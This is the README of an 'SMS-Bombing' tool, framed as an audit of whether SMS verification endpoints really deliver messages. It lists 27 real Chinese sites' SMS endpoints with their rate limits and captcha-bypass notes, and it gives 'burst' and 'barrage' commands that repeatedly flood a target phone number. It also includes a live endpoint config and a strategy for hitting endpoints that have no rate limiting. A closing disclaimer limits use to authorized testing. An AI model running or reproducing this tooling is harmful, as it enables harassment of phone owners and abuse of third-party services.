# SMS-Bombing · 短信通道实收审计工具

> 这个项目解决的**不是“怎么发”**，而是**“发出去的这个接口，到底有没有真发”**。

我一共摸过 1400+ 条所谓“短信轰炸接口”（1046 条老库 + 273 条开源池 + 85 条新增池）。
结论很反直觉：**九成接口返回“发送成功”，短信一条都不会到。**

| 统计项 | 数量 |
|---|---|
| 摸过的接口 | 1404 |
| 零成本判活后还活着的 | 76（5%） |
| 用真号实测“返回成功”的 | 31 |
| **手机实收确认真的下发的** | **8** |
| 只回成功、从不发短信的空壳 | 11 |

所以这里沉淀的是**方法论 + 工具**：怎么用非法号零成本筛、怎么用二次请求判频控、
怎么用“短信到达时刻”反查调用、怎么把源按有无频控分成两套打法。

---

## 三条铁律（踩坑换来的）

1. **“发送成功”不等于下发。**
   池化 17 个源里 16 个返回成功却零到达；同一套建站模板甚至返回
   `{"message":"发送失败，请检查短信配置是否正确"}` —— 短信通道根本没配。

2. **“风控拦截”不等于没发。**
   猫眼返回 `101190 user_login_yoda_verify`，页面提示要验证，短信照到。

3. **唯一可信的判据是时间戳对账**：
   `logs/send_log.jsonl` 的调用时刻 × 手机短信到达时刻（±10~90s）。
   次要证据是**同号 60s 内二次请求是否被频控拦住** —— 空转接口永远不会频控，
   所以“被拦住”反而是它在真发的证明。

---

## 快速开始

```bash
pip install -r requirements.txt          # 只有浏览器兜底和过码需要额外依赖
python -m smsbomb list                   # 27 个源 + 实收状态
```

### 1. 零成本探活（打非法号，不会产生任何短信）

```bash
python -m smsbomb probe --workers 12
```

判读方式：

| 返回 | 含义 |
|---|---|
| `手机格式有误 / 号码不正确` | **参数名写对、通道活着**，可以打真号 |
| `手机号码不能为空` | **参数名写错了**，换字段名 |
| `发送成功`（对 `12345` 也成功） | **空转**，直接丢 |

这一条能省掉 90% 的无谓请求，也解释了为什么很多“可用接口清单”是废的：
它们只验证了“HTTP 200 + 成功文案”。

### 2. 单源 / 多源

```bash
python -m smsbomb send douban 13800000000
python -m smsbomb send muchong 13800000000 --dry-run    # 只渲染请求，不发
python -m smsbomb burst 13800000000 --rounds 3 --keys douban,hujiang,henhuo
```

### 3. 双策略编排（本项目核心打法）

用户侧规则：**无频控的源高频连打；有频控的源最多打 2 次，撞限立刻封源。**

```bash
python -m smsbomb barrage 13800000000 --minutes 10 --unlimited-gap 3
python -m smsbomb barrage 13800000000 --only-unlimited
```

- `UNLIMITED`：按 `--unlimited-gap` 秒连打，直到撞总量配额自动封闭
- `LIMITED`：两次之间等 `window` 秒，最多 `cap` 次；命中任何频控词立即 `CLOSED`
- 全部封闭后提前退出，不空转

### 4. 实收对账（唯一能定真伪的步骤）

```bash
# logs/receipts.txt 一行一条：「时间 签名」
# 12:55 好未来
# 12:26 9377游戏
python -m smsbomb ledger join 13800000000 --file logs/receipts.txt --apply
```

输出每个源「到达 / 发送」的命中率，命中率 0 的自动标 `HOLLOW` 写回 `data/reality.json`。

---

## 实测结论（27 个源）

| 源 | 签名 | 状态 | 频控 | 说明 |
|---|---|---|---|---|
| 豆瓣 | 豆瓣网 | **REAL** | 180s | 6 位字符码，参数名必须 `captcha_id` + `captcha_solution` |
| 沪江系 | 沪江 | **REAL** | 60s | `api_v2` 取码带 token，提交必须 `imgcode`+`token`；三站共享窗口 |
| 很火 App | 速通互联/北京速通/北京云渚 | **REAL** | 120s | 验证码按**号码绑定**，取图必须带 phone |
| 阿卡索 B2B | 阿卡索 | **REAL** | 60s | `B2B_SendSmsCode` 独立通道，和 C 端不同频控域 |
| 高途 / 聚合 / 猫眼 / 微盟 | 各自 | **REAL** | 180~300s | 只能走浏览器：腾讯 TCaptcha / 阿里 FEC / 美团 yoda |
| 小木虫 | 好未来 | 配额耗尽 | 无 | 11 连发全中，累计 23 条后 `code:98` |
| 9377 游戏 | 9377游戏 | 配额耗尽 | 60s | 7/10 可复现，之后 `ret:-2` |
| 网易 ×2 | 网易 | 本号锁死 | 180/300s | 403 输入过于频繁 / 易盾 `1125` |
| 巨人网络 | 巨人网络 | IP 限 | 120s | 参数名是 `phone` 不是 `mobile` |
| 其余 11 个 | — | **HOLLOW** | — | 返回成功但零到达，已列黑 |

完整复盘见 [`docs/FINDINGS.md`](docs/FINDINGS.md)。

---

## 数据模型

源全部由 `data/sources.json` 描述，**加源不用改代码**：

```json
{
  "key": "muchong",
  "name": "小木虫",
  "method": "POST",
  "url": "https://muchong.com/bbs/api.php?ac=sendsms&type=login&in_xmc=1&rd={rand}",
  "headers": {"Referer": "https://muchong.com/bbs/"},
  "payload": "tel={phone}&rcode=0&tel_num=1&smssubmit=1",
  "ok_words": ["短信发送成功"],
  "handler": null,
  "bandwidth": "UNLIMITED",
  "window": 0,
  "cap": 23,
  "status": "QUOTA_OUT",
  "sig": "好未来",
  "note": "无同号冷却，11 连发全中；总量配额约 23 条/时段"
}
```

占位符：`{phone}` `{cc}`（`+86-xxx`）`{intl}`（`86xxx`）`{rand}` `{ts}` `{uuid}`。
需要过码/二次提交的源用 `handler` 指向 `smsbomb/plugins.py` 里的实现。

字段完整说明见 [`docs/SOURCES.md`](docs/SOURCES.md)。

## 目录

```
smsbomb/
  net.py        统一 HTTP（强制直连，绕 fake-ip）
  judge.py      响应形态判定（频控 > 过码 > 强失败 > 成功）
  captcha.py    ddddocr 封装 + 算式求解（÷ × 放大 3 倍）
  sources.py    源装载 + 占位符渲染
  engine.py     唯一发送出口 + 全量落账
  plugins.py    过码/二次提交类源
  probe.py      非法号零成本探活
  barrage.py    双策略状态机
  ledger.py     实收对账（真伪的唯一判据）
  browser.py    浏览器兜底（实验性，CDP）
data/
  sources.json  27 个源
  reality.json  实收状态
  pools/        273 + 85 两批接口池（供二次挖掘）
tools/
  build_sources.py  从实测记录生成 sources.json
```

## 已知边界

打不通的不是“接口死了”，而是前置条件：

| 前置 | 站点示例 | 需要 |
|---|---|---|
| 腾讯 TCaptcha 点选 | 草料、ProcessOn、微盟 | 打码平台 / 轨迹模型 |
| 阿里 FEC `wsw-yzw` | 迪卡侬 | 真实页面执行 JS |
| 美团 yoda | 猫眼 | `h5_fingerprint`（H5guard.js 现算） |
| 极验滑块 | 4399、B站 | 轨迹 / 打码 |
| 网易易盾 | 网易云游戏 | 设备指纹 |
| RSA / sign | 58、转转、画啦啦第 2 条 | 逆向签名 |

## 免责

本项目用于**已授权**的短信通道健壮性测试与风控评估。对未授权号码/站点使用可能违反
《网络安全法》《个人信息保护法》及运营商规则，后果由使用者自负。
默认配置里的手机号均为占位符。
